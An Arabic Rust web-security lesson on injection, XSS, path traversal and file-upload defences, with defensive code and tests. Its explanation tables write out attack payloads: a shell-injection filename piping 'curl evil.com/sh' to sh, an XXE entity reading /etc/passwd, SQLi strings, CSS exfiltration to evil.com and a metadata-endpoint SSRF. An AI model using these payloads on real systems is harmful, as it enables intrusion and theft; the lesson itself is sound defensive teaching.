# 6.4 الحقن وتنفيذ الشيفرات ورفع الملفات (`SQLi`, `SSTI`, `XSS`, `XXE`, `Deserialization` & `ReDoS`)

تنشأ جميع ثغرات **الحقن (`Injection`)** من خلل معماري واحد: **دمج البيانات غير الموثوقة مع بنية التعليمات (Code/Query/Template/Command/Path)** في سلسلة نصية واحدة قبل تحليلها.

والحل الجذري في Rust هو فصل البيانات عن البنية بواسطة **الأنواع الصارمة** — استعلامات معلَّمة (`sqlx::query!`)، قوالب مُترجَمة وقت البناء (`Askama`)، تمرير وسائط العمليات كمصفوفة (`Command::arg`)، ترميز سياقي (`ammonia`)، وتحقق صارم من البايتات السحرية (`Magic Bytes`) ومسارات الأرشيف.

**خريطة الدرس:** نبدأ بالمبدأ الواحد لكل ثغرات الحقن (تحويل النص غير الموثوق إلى قائمة سماح مغلقة)، ثم نبني دفاعات Rust المتدرّجة (`enum` لمعرّفات SQL، منع `Zip Slip`، فحص `Magic Bytes`، والترميز السياقي لـ `JavaScript` عبر `escape_js_script_string`)، ثم الحزم الإنتاجية (`sqlx`، `Askama`، `ammonia`، `regex`)، ثم نفصّل `SQLi` و`SSTI` و`Command Injection` و`XXE` و`XSS` ورفع الملفات و`ReDoS`.

- **التطبيق المرجعي المرافق:** راجع قوائم سماح `ORDER BY` وحلّ المسارات الآمن وترميم `HTML` وفحص `Magic Bytes` وتجريد `EXIF` في [`src/injection.rs`](../examples/level-06-web-security/src/injection.rs) ضمن [`level-06-web-security`](../examples/level-06-web-security/) عبر `cargo test --manifest-path examples/Cargo.toml -p level-06-web-security`.
- **مختبر بداية عملي (`Starter Lab`):** طبّق التمارين 3–6 (`safe_join_relative_path`، `SortColumn`/`OrderByClause`، `escape_html`، و`validate_image_magic_bytes`) في [`src/injection_csrf.rs`](../exercises/ex-06-web-security/src/injection_csrf.rs) ضمن `ex-06-web-security` عبر `cargo test --manifest-path exercises/Cargo.toml -p ex-06-web-security`.

## المبدأ الواحد لكل ثغرات الحقن: فصل البيانات عن البنية بالأنواع

سواء كان الهدف `SQL` أو مسار ملف أو قالب `HTML`، فإن القاعدة الذهبية واحدة: **لا تُمرِّر سلسلة نصية خام من المستخدم إلى موضع بنيوي**. حوّلها عند الحدود إلى نوع مغلق (`enum`) أو ثابت مقيَّد، وارفض أي قيمة خارج قائمة السماح:

```rust
fn parse_sort_dir(raw: &str) -> Result<&'static str, &'static str> {
    match raw { "asc" => Ok("ASC"), "desc" => Ok("DESC"), _ => Err("invalid direction") }
}

assert_eq!(parse_sort_dir("desc"), Ok("DESC"));
assert!(parse_sort_dir("asc; DROP TABLE users--").is_err());
```

الآن نطبّق هذا المبدأ على معرّفات `SQL` ومسارات الأرشيف (`Zip Slip`) وفحص `Magic Bytes`:

## مثال عملي: قائمة بيضاء `enum` لـ SQL، منع `Zip Slip`، وفحص `Magic Bytes`

### 1) قائمة بيضاء `enum` لـ `ORDER BY` واحتواء المسارات ضد `Path Traversal` / `Zip Slip`

```rust
use std::path::{Component, Path, PathBuf};

// 1) منع SQLi في المعرّفات الديناميكية (ORDER BY لا يقبل معاملات $1 في SQL!) عبر enum مغلق
#[derive(Clone, Copy)]
enum SortColumn { CreatedAt, Price }

impl SortColumn {
    fn from_user(raw: &str) -> Result<Self, &'static str> {
        match raw {
            "created_at" => Ok(Self::CreatedAt),
            "price" => Ok(Self::Price),
            _ => Err("invalid sort column"),
        }
    }
    fn as_sql_ident(self) -> &'static str {
        match self { Self::CreatedAt => "created_at", Self::Price => "price" }
    }
}

// 2) منع Path Traversal و Zip Slip: رفض أحرف التحكم، الشرطات العكسية، المسارات المطلقة، وبادئات الأقراص (C:) و `..`
fn safe_enclosed_join(base: &Path, untrusted_rel: &str) -> Result<PathBuf, &'static str> {
    if untrusted_rel.is_empty()
        || untrusted_rel.chars().any(char::is_control)
        || untrusted_rel.contains('\\')
        || untrusted_rel.starts_with('/')
    {
        return Err("path traversal / zip slip blocked");
    }
    let mut clean = PathBuf::new();
    for comp in Path::new(untrusted_rel).components() {
        match comp {
            Component::Normal(part) => {
                if part.to_string_lossy().contains(':') { return Err("drive prefix blocked"); }
                clean.push(part);
            }
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err("path traversal / zip slip blocked");
            }
        }
    }
    if clean.as_os_str().is_empty() { return Err("empty path"); }
    Ok(base.join(clean))
}

fn main() {
    assert_eq!(SortColumn::from_user("price").unwrap().as_sql_ident(), "price");
    assert!(SortColumn::from_user("price; DROP TABLE users--").is_err());

    let base = Path::new("/var/app/uploads");
    assert_eq!(safe_enclosed_join(base, "avatars/u1.png").unwrap(), PathBuf::from("/var/app/uploads/avatars/u1.png"));
    assert!(safe_enclosed_join(base, "../../etc/passwd").is_err());
    assert!(safe_enclosed_join(base, "/etc/shadow").is_err());
    assert!(safe_enclosed_join(base, "..\\..\\etc\\passwd").is_err());
    assert!(safe_enclosed_join(base, "C:evil.txt").is_err());
    assert!(safe_enclosed_join(base, "pic\0.png").is_err());
    println!("SQL enum & Zip Slip guards verified");
    // SQL enum & Zip Slip guards verified
}
```

### 2) فحص `Magic Bytes` لرفع الملفات والترميز السياقي لـ `JavaScript` ضد `XSS`

**ثوابت الحقن واحتواء المسارات قبل الانتقال لرفع الملفات و `XSS`:**
- **إغلاق معرّفات `SQL` بـ `enum`:** لأن معاملات `$1` لا تصلح لأسماء الأعمدة في `ORDER BY`، فإن `SortColumn::from_user` يحصر الخيارات بقائمة بيضاء ثابتة.
- **احتواء المسارات (`safe_enclosed_join`):** رفض `\` و `/` البادئة و `..` وبادئة القرص `C:` وأحرف التحكم (`\0`) يمنع `Path Traversal` و `Zip Slip` قبل لمس نظام الملفات.
- **الدفاع التالي (`Magic Bytes` والترميز السياقي):** لا يجوز الوثوق بامتداد الملف أو `Content-Type`، ولكل سياق إخراج ترميزه الخاص؛ فإدراج نص داخل سلسلة `JavaScript` ضمن `<script>` يتطلب ترميز `\` والاقتباسات و `<`/`>` (`\u003C`/`\u003E`) لمنع كسر الوسم بـ `</script>`، بينما يتطلب سياق `HTML` (كما في تمرين `escape_html` بالمختبر) ترميز كيانات `HTML` الخمسة:

```rust
// فحص أوّلي لـ Magic Bytes بدل الوثوق بالامتداد أو Content-Type
// في الإنتاج: أعد ترميز الصورة وقدّمها مع X-Content-Type-Options: nosniff و Content-Disposition: attachment.
#[derive(Debug, PartialEq, Eq)]
enum SafeImageKind { Png, Jpeg }

fn sniff_safe_image(bytes: &[u8]) -> Result<SafeImageKind, &'static str> {
    if bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]) {
        Ok(SafeImageKind::Png)
    } else if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        Ok(SafeImageKind::Jpeg)
    } else {
        Err("unsupported magic bytes")
    }
}

// ترميز سياقي لسلسلة JavaScript داخل وسم <script>: يمنع كسر الاقتباس وكسر الوسم عبر </script>
fn escape_js_script_string(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '\\' => out.push_str(r"\\"),
            '"' => out.push_str(r#"\""#),
            '\'' => out.push_str(r"\'"),
            '\n' => out.push_str(r"\n"),
            '\r' => out.push_str(r"\r"),
            '<' => out.push_str(r"\u003C"),
            '>' => out.push_str(r"\u003E"),
            '&' => out.push_str(r"\u0026"),
            '\u{2028}' => out.push_str(r"\u2028"),
            '\u{2029}' => out.push_str(r"\u2029"),
            _ => out.push(ch),
        }
    }
    out
}

fn main() {
    assert_eq!(sniff_safe_image(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0]), Ok(SafeImageKind::Png));
    assert!(sniff_safe_image(b"<svg onload=alert(1)>").is_err());
    assert_eq!(
        escape_js_script_string("</script><script>alert('x')</script>"),
        r"\u003C/script\u003E\u003Cscript\u003Ealert(\'x\')\u003C/script\u003E"
    );
    println!("Magic Bytes & contextual JS script-string escape verified");
    // Magic Bytes & contextual JS script-string escape verified
}
```

### الحزم الإنتاجية في Rust (`sqlx`, `Command`, `Askama`, `ammonia`, `regex`)

**كيف تتوسع البدائيات التعليمية السابقة إلى حزم Rust الإنتاجية؟**
- **تنفيذ الأوامر بلا غلاف `shell` (`Command::new` + `--`):** تمرير المسار كوسيط مستقل بعد فاصل `--` يغلق `Command Injection` و`Argument Injection` معًا.
- **تعقيم `HTML` الغني عبر `ammonia` بدل `Regex`:** البدء بـ `Builder::empty()` وإضافة الوسوم المسموحة فقط يضمن فشلًا مغلقًا أمام متجهات `XSS` المتطورة.
- **مناعة `regex` ضد `ReDoS`:** يضمن محرك `regex` في Rust زمنًا خطيًا `O(n)` بلا تراجع أسي، حتى على أنماط مثل `^(a+)+$`.

```rust,ignore
// [خارجي: يتطلب ammonia, regex, std::process::Command]
use std::process::Command;

// ✅ Command Injection Prevention: تمرير كل وسيط كعنصر مستقل بلا غلاف shell (لا sh -c!)
fn run_pdf_info(safe_file: &std::path::Path) -> std::io::Result<std::process::Output> {
    Command::new("/usr/bin/pdfinfo")
        .arg("--") // إنهاء خيارات العلم لمنع Argument Injection مثل --help أو -o
        .arg(safe_file)
        .output()
}

// ✅ تعقيم HTML الغني (Rich Text) عبر ammonia بقائمة بيضاء صارمة تبدأ فارغة بدل Regex
fn sanitize_user_html(dirty: &str) -> String {
    ammonia::Builder::empty()
        .add_tags(["b", "i", "code", "p"])
        .clean(dirty)
        .to_string()
}

// ✅ محرك regex في Rust يضمن تعقيدًا خطيًا O(n) بلا تراجع (Backtracking) -> مناعة ضد ReDoS!
fn match_linear_time(input: &str) -> bool {
    let re = regex::Regex::new(r"^(a+)+$").unwrap();
    re.is_match(input) // يعمل في ميكروثوانٍ حتى على "a".repeat(100_000) + "!"
}
```

**نقطة فحص قبل الخطأ القريب:**
- **لماذا نُشغّل `--` قبل `safe_file` في `Command::new`؟** لأن اسم ملف يبدأ بشرطة مثل `-o` أو `--help` يُفسَّر كخيار للبرنامج ما لم تُنهِ الخيارات بـ `--`.
- **حصر السطح وقت الترجمة (`enum`):** تمامًا كما منعنا `Command Injection` بفصل البيانات عن الأوامر، نمنع `SQLi` في `ORDER BY` بمنع قبول `String` خام أصلًا.
- **توقّع الخطأ القريب:** ماذا يحدث عندما تستقبل دالة `build_order_clause` النوع `SortColumn` فقط ويحاول مستدعٍ تمرير سلسلة قادمة من المستخدم؟

### خطأ قريب (Near-Miss): تمرير اسم عمود ديناميكي (`String`) حيث يُشترط `enum` ثابت

```rust
enum SortColumn { CreatedAt, Price }
fn build_order_clause(col: SortColumn) -> &'static str {
    match col { SortColumn::CreatedAt => "ORDER BY created_at", SortColumn::Price => "ORDER BY price" }
}

let user_sort = String::from("created_at; SELECT pg_sleep(5)--");
// ❌ محاولة تمرير مدخل المستخدم النصي مباشرة بدل تحويله عبر SortColumn::from_user
let _ = build_order_clause(user_sort); // E0308: expected `SortColumn`, found `String`
```

**لماذا يفشل؟** المترجم يفرض المرور عبر قائمة بيضاء مغلقة (`SortColumn`)؛ لأن المعاملات المربوطة (`$1`) في SQL لا تصلح لأسماء الأعمدة والجداول، فإن حصرها بـ `enum` يمنع **Time-based Blind SQLi** في جملة `ORDER BY` وقت الترجمة.

---

## تشريح ثغرات الحقن وتنفيذ الشيفرات ورفع الملفات

### 1. حقن `SQL` (`Union` / `Error` / `Blind`) وحقن `NoSQL` / `LDAP` / `XPath`

- **`Union-based SQLi`:** عندما تعود نتائج الاستعلام مباشرةً في الصفحة، يدمج المهاجم استعلامًا ثانيًا عبر `' UNION SELECT username, password_hash FROM users--` (بعد مطابقة عدد الأعمدة وأنواعها) لسحب جداول كاملة في استجابة واحدة.
- **`Error-based SQLi`:** عندما يعرض الخادم أخطاء قاعدة البيانات الخام، يجبر المهاجم القاعدة على إطلاق خطأ تحويل نوع يحمل البيانات السرية داخل رسالة الخطأ مثل `' AND 1=CAST((SELECT current_user) AS INT)--`.
- **`Boolean-based Blind SQLi`:** لا يعرض التطبيق أخطاء SQL ولا نتائج الاستعلام، لكنه يغيّر استجابته (مثل `200 OK` مقابل `404` أو «موجود» مقابل «غير موجود») عند حقن شرط منطقي مثل `' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'--` فيستخرج المهاجم البيانات حرفًا بحرف.
- **`Time-based Blind SQLi`:** عندما تكون الاستجابة متطابقة دائمًا، يحقن المهاجم تأخيرًا شرطيًا مثل `'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` ويقيس زمن الاستجابة لاستخراج القاعدة كاملة.
- **`Second-Order SQLi` (حقن SQL من الدرجة الثانية):** يُخزَّن المدخل الخبيث (مثل اسم المستخدم `admin'--`) بأمان عبر استعلام `INSERT` معلَّم، لكن لاحقًا تقرؤه خدمة خلفية أو تقرير إداري أو مهمة مجدولة وتدمجه مباشرةً داخل سلسلة SQL غير معلَّمة (`format!("SELECT * FROM logs WHERE user = '{}'", row.username)`)! **القاعدة الذهبية:** لا تثق بالبيانات المقروءة من قاعدة بياناتك نفسها — اجعل **كل** استعلام معلَّمًا دون استثناء.
- **الدفاع في Rust:** استخدام الاستعلامات المعلَّمة (`sqlx::query!` أو `libsql::params!`) لكل قيمة، و`enum` مغلق لكل اسم عمود/جدول/اتجاه ترتيب (`ASC`/`DESC`).
- **`NoSQL Injection`:** تمرير JSON غير مقيّد النوع إلى MongoDB مثل `{"username": {"$ne": ""}, "password": {"$ne": ""}}` لتجاوز تسجيل الدخول؛ في Rust، فك التسلسل إلى `struct LoginDto { username: String, password: String }` يرفض كائنات `$ne`/`$gt` تلقائيًا عند الطبقة الأولى!
- **`LDAP` و`XPath` Injection:** حقن `*)(uid=*))(|(uid=*` في استعلامات LDAP أو `' or '1'='1` في XPath؛ الدفاع هو ترميز الأحرف الخاصة وفق RFC 4515 لـ LDAP واستخدام استعلامات XPath معلَّمة (`XPath variables`) بدل دمج السلاسل.

### 2. `SSTI → RCE`، `Command Injection`، و`XXE`

| الثغرة | آلية الاستغلال | الدفاع الجذري في Rust |
| --- | --- | --- |
| **`SSTI → RCE`** (حقن قوالب الخادم) | تمرير مدخل المستخدم كقالب (`{{7*7}}` ثم استدعاء دوال النظام في Jinja2/Twig/Handlebars) فيُنفَّذ كشيفرة على الخادم | استخدام قوالب **مُترجَمة وقت البناء** مثل **`Askama`** (`#[derive(Template)]`) التي تترجم القالب إلى كود Rust قبل النشر وتُرمّز HTML تلقائيًا، وعدم تمرير مدخل المستخدم كسلسلة قالب أبدًا |
| **`Command Injection`** | استدعاء `sh -c "convert " + filename`؛ فيرسل المهاجم `a.png; curl evil.com/sh \| sh` | استخدام `std::process::Command::new("/usr/bin/convert").arg("--").arg(path)` دون `sh -c` أبدًا (يمرر الوسائط مباشرة إلى `execve` بلا تفسير غلاف) |
| **`XXE`** (الكيانات الخارجية في XML) | حقن `<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><r>&f;</r>` لقراءة ملفات الخادم أو تنفيذ SSRF أو هجوم **Billion Laughs** (DoS) | استخدام محلّلات XML آمنة افتراضيًا في Rust مثل **`quick-xml`** أو **`roxmltree`** (لا تحل الكيانات الخارجية ولا تقرأ الملفات/الشبكة افتراضيًا) وتعطيل DTD تمامًا |

### 3. اجتياز المسار (`Path Traversal`)، التضمين المحلي للملفات (`LFI`)، وانزلاق الأرشيف (`Zip Slip`)

- **`Path Traversal`:** إرسال `../../../../etc/passwd` أو `%2e%2e%2f` لقراءة ملفات خارج الدليل المسموح.
- **التضمين المحلي للملفات (`Local File Inclusion — LFI`):** تمرير معامل مستخدم (مثل `?lang=../../etc/passwd` أو `?template=...`) لتحديد ملف يُقرأ أو يُضمَّن في الاستجابة/القالب، ما يكشف أسرار النظام (مثل `/proc/self/environ`) أو يرقى إلى `RCE` عبر تسميم السجلات (`Log Poisoning`). في Rust، لا تمرّر مسارًا خامًا إلى `fs::read`؛ حوّل المعامل إلى **`enum` قائمة بيضاء مغلقة** (مثل `Locale::Ar | Locale::En`) أو قيّده عبر `safe_enclosed_join` + `canonicalize` + `cap-std`.
- **`Zip Slip`:** ملف `.zip` أو `.tar` يحوي مدخلًا باسم `../../../../var/www/shell.php` أو رابطًا رمزيًا (`Symlink`) يشير إلى `/etc/cron.d/`؛ عند فك الضغط الساذج يكتب المهاجم فوق ملفات النظام!
- **الدفاع في Rust:** استخدام `zip::ZipFile::enclosed_name()` (التي ترفض `..` والمسارات المطلقة)، رفض الروابط الرمزية (`!file.is_symlink()`)، والتحقق بعد `fs::canonicalize()` أن المسار النهائي يبدأ بـ `canonical_base` (`starts_with`)، أو استخدام حزمة `cap-std` القائمة على القدرات (`Capability-Based FS`).

### 4. التغطية الكاملة لثغرات `XSS` (جميع الأنواع وتجاوزات `CSP` و`WAF`)

| نوع `XSS` | آلية الهجوم | الدفاع الهندسي الدقيق |
| --- | --- | --- |
| **`Stored XSS`** | حفظ حمولة خبيثة في قاعدة البيانات (تعليق، اسم، ملف) فتُنفَّذ في متصفح كل زائر | ترميز سياقي عند الإخراج (HTML/Attribute/JS/URL) + تعقيم HTML الغني عبر **`ammonia`** |
| **`Reflected XSS`** | عكس معامل من الرابط (`?q=<script>...`) مباشرة في صفحة HTML | عدم حقن أي مدخل خام في HTML؛ تعيين `Content-Type: application/json` + `X-Content-Type-Options: nosniff` في واجهات API |
| **`DOM XSS`** | شيفرة JavaScript في المتصفح تكتب `location.hash` داخل `innerHTML` أو `eval` أو `document.write` دون مرور بالخادم | استخدام `textContent` بدل `innerHTML`، وتفعيل **Trusted Types** في `CSP` |
| **`Stored XSS via File Extension` (`.docx` / `SVG`)** | رفع ملف **SVG** يحوي `<script>` أو `<svg onload=alert(1)>` أو أرشيف **`.docx`** (وهو ZIP يحوي XML) يُقدَّم بنفس الأصل (`same-origin`) فيُنفّذه المتصفح كصفحة نشطة! | تقديم الملفات المرفوعة من **نطاق معزول منفصل (`usercontent.example-cdn.com`)** + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + `Content-Security-Policy: default-src 'none'; sandbox` |
| **`Stored XSS via CSRF`** | إجبار الضحية أو المشرف عبر `CSRF` على حفظ حمولة `XSS` في ملف شخصي أو إعداد نظام، أو تصعيد `Self-XSS` (راجع [6.3 أنماط هجوم CSRF](03-csrf-clickjacking-cors-and-cswsh.md)) | دمج حماية `CSRF` (`HMAC Double-Submit` / `Synchronizer Token`) مع ترميز المخرجات السياقي و`CSP` الصارم |
| **`XSS with CSP Bypass`** | تجاوز سياسة `CSP` ضعيفة تحتوي `'unsafe-inline'` أو قائمة بيضاء لنطاقات CDN تستضيف نقاط **JSONP** أو مكتبات Angular قديمة (`https://cdn.example.com/jsonp?callback=alert`) | استخدام **Strict CSP** مبني على **`nonce-<CSPRNG>`** عشوائي لكل طلب أو **`sha256-...`** + `'strict-dynamic'` و`object-src 'none'` و`base-uri 'none'` (بلا `'unsafe-inline'` وبلا قوائم نطاقات CDN عريضة) |
| **`XSS WAF Bypass`** | تجاوز مرشّحات Regex/WAF عبر الترميز المزدوج، أحرف التحكم، أو **Mutation XSS (`mXSS`)** حيث يعيد محلّل HTML في المتصفح تشكيل وسم بريء مثل `<math><mtext><style>` إلى `<script>` | **لا تعتمد على WAF كخط دفاع أول**؛ عالج الجذر بترميز سياقي صارم + تعقيم مبني على محلّل HTML5 حقيقي (`ammonia` المبنية على `html5ever`) |
| **`DOM Clobbering`** | عندما يسمح معقّم HTML بسمات `id`/`name`، يحقن المهاجم `<a id="appConfig" href="https://evil.com">` أو `<form id="x"><input name="y"></form>` ليحجب متغيّرات `window.*`/`document.*` العالمية ويختطف مسارات السكربتات أو يتجاوز `CSP` | تجريد أو إضافة بادئة إلزامية لسمات `id`/`name` داخل `ammonia`، وتجنّب الاعتماد على متغيّرات `window.*` العالمية غير المعرَّفة صراحةً (`const` محلي + `Object.hasOwn`) |
| **غزو الـ CDN ونقص `SRI`** | اختراق CDN خارجي لتعديل مكتبة JS/CSS وحقن skimmer أو XSS في جميع المواقع المستهلكة | فرض **سلامة الموارد الفرعية (`Subresource Integrity — SRI`)** عبر `integrity="sha384-..." crossorigin="anonymous"` على كل `<script>`/`<link>` خارجي مع `Strict CSP` |
| **`CSS Injection` (تسريب بمحدِّدات السمات)** | عند السماح بحقن CSS (`<style>` أو `style=""`)، يستخرج المهاجم رموز CSRF أو القيم السرية حرفًا بحرف عبر محدِّدات السمات: `input[name="csrf"][value^="a"] { background: url(https://evil.com/l?c=a); }` أو `@import` متسلسلة | حظر أي CSS غير موثوق تمامًا، فرض `CSP: style-src 'self' 'nonce-...'` بلا `'unsafe-inline'`، وعدم وضع الأسرار داخل سمات DOM |

### 5. أمن رفع الملفات (`File Upload Security`) وخطوط معالجة الوسائط والمستندات

- **الملفات متعددة الأوجه (`Polyglots`) وفخ `contains_html_polyglot`:**
  - **آلية الهجوم وعيوب الفحص النصي:** ملف واحد قد يكون صالحًا كصورة `GIF89a` **و** كشيفرة JavaScript/HTML (`GIF89a/*<script>alert(1)</script>*/`)! فحص الامتداد أو `Content-Type` يفشل تمامًا، كما أن **البحث النصي في البايتات الخام (`contains_html_polyglot`)** ضد `<script` أو `<svg` يعاني مشكلتين: (1) **تجاوزات حقيقية** مثل `<img src=x onerror=...>`، و(2) **إنذارات كاذبة (`False Positives`)** لأن بيانات `DEFLATE` المضغوطة داخل `PNG`/`JPEG` قد تحتوي مصادفةً تسلسلات بايتات تطابق وسمًا!
  - **الدفاع الإنتاجي الوحيد:** **فك الترميز المحدود بالأبعاد → إعادة الترميز (`Re-encode`) → التقديم من أصل معزول + `X-Content-Type-Options: nosniff` + `Content-Disposition: attachment`**.
- **فيضان البكسلات (`Pixel Flood` / Decompression Bomb) وفحص `CRC-32`:** صورة `PNG` بحجم 50 KiB فقط قد تعلن في مقطع `IHDR` أبعادًا ضخمة (`65535 × 65535` ≈ 4.29 مليار بكسل → أكثر من `16 GiB` في الذاكرة عند فك الترميز RGBA!) فتسقط الخادم بـ `OOMKilled` فورًا! يجب فحص أبعاد `IHDR` **قبل** فك الترميز (رفض `0` وأي صورة يتجاوز `width * height` سقفًا صارمًا مثل 25 ميجابكسل)؛ وفي الإنتاج، يجب أيضًا التحقق من **مجموع التحقق `CRC-32`** لمقطع `IHDR` واستخدام حدود حزمة `image::Limits` قبل فك الضغط.
- **حزمة الدفاع الخماسية لرفع الملفات:**
  1. التحقق من **`Magic Bytes`** + **سقف أبعاد `Pixel Flood` و`CRC-32`** + **فك الترميز وإعادة الترميز (`Re-encoding`)** لتدمير أي حمولة Polyglot أو `EXIF`.
  2. توليد **اسم ملف عشوائي (`UUIDv4`)** وتجاهل اسم الملف القادم من العميل (منع `Path Traversal` وحقن الامتدادات).
  3. منع تنفيذ `SVG` و`.html` و`.docx` داخل الأصل الرئيسي؛ فرض **`Content-Disposition: attachment`** و **`X-Content-Type-Options: nosniff`** (لمنع المتصفح من تخمين النوع `MIME Sniffing`).
  4. تخزين الملفات وتقديمها من **نطاق تخزين معزول (`Sandbox Domain`)** بلا كوكيز جلسة.
  5. فرض سقف صارم لحجم الملف ومعدل الرفع (منع ملء القرص و`Zip Bombs`).

```rust
// حارس Pixel Flood لـ PNG IHDR: يرفض الأبعاد الصفرية أو الضخمة قبل تخصيص أي بافر بكسل!
// ملاحظة إنتاجية: تحقّق أيضًا من CRC-32 لمقطع IHDR (البايتات 29..33) واستعمل image::Limits عند فك الترميز الكامل.
fn validate_png_ihdr_dimensions(bytes: &[u8], max_pixels: u64) -> Result<(u32, u32), &'static str> {
    const PNG_SIG: [u8; 8] = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A];
    if bytes.len() < 33 || !bytes.starts_with(&PNG_SIG) {
        return Err("invalid or truncated PNG header");
    }
    let chunk_len = u32::from_be_bytes([bytes[8], bytes[9], bytes[10], bytes[11]]);
    if chunk_len != 13 || &bytes[12..16] != b"IHDR" {
        return Err("missing or malformed IHDR chunk");
    }
    let width = u32::from_be_bytes([bytes[16], bytes[17], bytes[18], bytes[19]]);
    let height = u32::from_be_bytes([bytes[20], bytes[21], bytes[22], bytes[23]]);
    if width == 0 || height == 0 {
        return Err("zero PNG dimension rejected");
    }
    let pixels = (width as u64)
        .checked_mul(height as u64)
        .ok_or("pixel count overflow")?;
    if pixels > max_pixels {
        return Err("Pixel Flood dimension ceiling exceeded");
    }
    Ok((width, height))
}

fn main() {
    let make_png_ihdr = |w: u32, h: u32| -> Vec<u8> {
        let mut buf = vec![0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A];
        buf.extend_from_slice(&13u32.to_be_bytes());
        buf.extend_from_slice(b"IHDR");
        buf.extend_from_slice(&w.to_be_bytes());
        buf.extend_from_slice(&h.to_be_bytes());
        buf.extend_from_slice(&[8, 6, 0, 0, 0]); // bit depth, color type, compression, filter, interlace
        buf.extend_from_slice(&[0, 0, 0, 0]);    // موضع CRC-32 (يتطلب التحقق في الإنتاج)
        buf
    };
    const MAX_PIXELS: u64 = 25_000_000; // 25 MP
    assert_eq!(validate_png_ihdr_dimensions(&make_png_ihdr(1920, 1080), MAX_PIXELS), Ok((1920, 1080)));
    assert!(validate_png_ihdr_dimensions(&make_png_ihdr(0, 100), MAX_PIXELS).is_err());
    assert!(validate_png_ihdr_dimensions(&make_png_ihdr(65_535, 65_535), MAX_PIXELS).is_err());
    println!("PNG Pixel Flood IHDR guard verified");
    // PNG Pixel Flood IHDR guard verified
}
```

- **ثغرات `SSRF`/`LFI`/`RCE` في خطوط معالجة الوسائط والمستندات (`PDF`, `HTML-to-PDF`, `FFmpeg`, `ImageMagick`, `LaTeX`):**
  - **`HTML-to-PDF`** (`wkhtmltopdf`, Headless Chrome, WeasyPrint): حقن `<iframe src="http://169.254.169.254/latest/meta-data/">` أو `<link rel="attachment" href="file:///etc/passwd">` يحوّل مولّد الفواتير إلى `SSRF` أو `LFI`!
  - **`FFmpeg`:** تمرير قائمة تشغيل `HLS (.m3u8)` أو بروتوكول `concat:`/`file://`/`http://` يقرأ ملفات محلية أو يضرب خدمات داخلية؛ قيّد البروتوكولات صراحةً بـ `-protocol_whitelist file,pipe` (أو عطّل الشبكة تمامًا).
  - **`ImageMagick`:** مفوِّضات (`Delegates`) مثل `SVG`/`MVG`/`Ghostscript` (`ephemeral:`, `https:`, `|cmd`) أدّت تاريخيًا لثغرات `ImageTragick` و`RCE`/`LFI`؛ قفل `policy.xml` أو استبدلها بمحللات Rust الآمنة (`image`).
  - **`LaTeX`:** أوامر `\input{/etc/passwd}` و`\openin` و`\write18{id}` تؤدي إلى `LFI` و`RCE`؛ شغّل دائمًا بـ `--no-shell-escape` و`openin_any=p`.
  - **الدفاع المعماري الموحّد:** فضّل حزم Rust النقية (`image`, `lopdf`)، وعند الاضطرار لأداة خارجية شغّلها داخل **حاوية معزولة بلا شبكة (`network: none`)**، نظام ملفات للقراءة فقط، غير جذرية، ومقيدة بـ `seccomp`/`Landlock` ومهلة زمنية صارمة.

### 6. أخطاء التوافق في تحليل `JSON` (`JSON Interoperability Bugs`)، وحقن `CRLF` والسجلات (`Log / ANSI Injection`)

| الثغرة | آلية الهجوم وتباين المحلّلات | الدفاع المعماري في Rust |
| --- | --- | --- |
| **مفاتيح `JSON` المكررة (`First-Wins` vs `Last-Wins`)** | إرسال `{"role":"user","role":"admin"}`؛ البوابة تقرأ الأول (`user`)، بينما `serde_json::Value`/`HashMap`/`#[serde(flatten)]` تستبدل المفتاح بصمت (`Last-Wins` -> `admin`) | استخدم **هياكل DTO صريحة** (`#[derive(Deserialize)]`) ترفض التكرار بـ `serde::de::Error::duplicate_field`؛ وللخرائط الديناميكية استخدم `serde_with::rust::maps_duplicate_key_is_error` أو `Visitor` مخصصًا |
| **هروب `Unicode` والبدائل المنفردة (`Surrogates`)** | تمرير `"\u0061dmin"` لتجاوز WAF نصي، أو بدائل UTF-16 غير مقترنة (`\uD800`) تسبّب بتر النص أو اختلاف التفسير بين Go/JS/Python وRust | فحص الصلاحيات **بعد** فك التسلسل الكامل إلى DTOs مطبَّعة في Rust (`serde_json` يرفض البدائل المنفردة غير الصالحة افتراضيًا) |
| **فقدان دقة أعداد `64-bit` في `JSON`** | محركات JavaScript تمثّل الأعداد بـ IEEE-754 `f64` (أقصى عدد صحيح دقيق `2^53 - 1 = 9007199254740991`)؛ فيتحول `account_id: 9007199254740993` في المتصفح إلى `9007199254740992` (تصادم حسابات/`IDOR` بين الواجهة وخادم Rust `u64`!) | تسلسل معرّفات `u64`/`i64` و`Snowflake` **كسلاسل نصية** (`"9007199254740993"`) في عقود JSON بين Rust وJS |
| **حقن `CRLF` وتقسيم الاستجابة (`HTTP Response Splitting`)** | حقن `\r\nSet-Cookie: session=evil` أو `\r\n\r\n<script>...` داخل قيمة ترويسة (`Location` أو `Content-Disposition`) مبنية يدويًا كنص | استخدام نوع **`http::HeaderValue::from_str`** الذي يرفض `\r` و`\n` وأحرف التحكم تلقائيًا وقت الإنشاء، وعدم بناء استجابات HTTP بـ `format!` |
| **حقن السجلات ورموز `ANSI` (`Log / ANSI Escape Injection`)** | حقن `\n[INFO] admin login ok` لتزوير سجل التدقيق، أو تسلسلات **`ANSI Escape`** (`\x1b[31m`, `\x1b]0;...`) لتضليل المحلل الأمني أو استغلال ثغرات طرفيات المشغّلين | استخدام التسجيل المهيكل **`JSON`** (`tracing_subscriber::fmt().json()`) + تعقيم/إزالة جميع أحرف التحكم (`< 0x20`, `0x7f`, `\x1b`) من الحقول النصية |

```rust
// كاشف أخطاء توافق JSON (فقدان دقة JS > 2^53-1) + تعقيم السجلات ضد Log/CRLF/ANSI Injection
const JS_MAX_SAFE_INTEGER: u64 = (1u64 << 53) - 1; // 9_007_199_254_740_991

